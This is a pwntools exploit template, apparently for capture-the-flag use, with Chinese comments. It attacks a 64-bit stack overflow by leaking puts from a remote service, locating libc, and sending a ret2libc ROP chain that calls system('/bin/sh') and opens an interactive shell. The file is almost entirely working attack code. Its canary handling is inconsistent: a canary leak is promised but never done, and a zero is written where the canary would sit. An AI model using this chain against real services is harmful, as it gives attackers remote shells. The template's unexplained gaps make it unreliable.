from pwn import *

# 适用：64 位栈溢出 + 泄 GOT + ret2libc（有 canary 时先泄 canary）
context(arch='amd64', os='linux', log_level='info')

HOST = 'HOST'
PORT = 9999
OFFSET = 0x48            # 到 canary 的偏移（无 canary 就是到返回地址）
POP_RDI = 0x4011b6       # pop rdi; ret
RET = 0x401016           # ret，用于 16 字节对齐

elf = ELF('./chal')
libc = ELF('./libc.so.6')
p = remote(HOST, PORT)

# ① 泄 canary / libc（按题目给的泄漏点改）
p.recvuntil(b'puts = ')
puts_leak = int(p.recvline(), 16)
libc.address = puts_leak - libc.sym['puts']
print('[libc] base = %#x' % libc.address)

# ② 构造 ROP
payload = b'A' * OFFSET
payload += p64(0)                          # saved rbp 占位
payload += p64(RET)                        # 栈对齐
payload += p64(POP_RDI) + p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.sym['system'])

p.sendline(payload)
p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
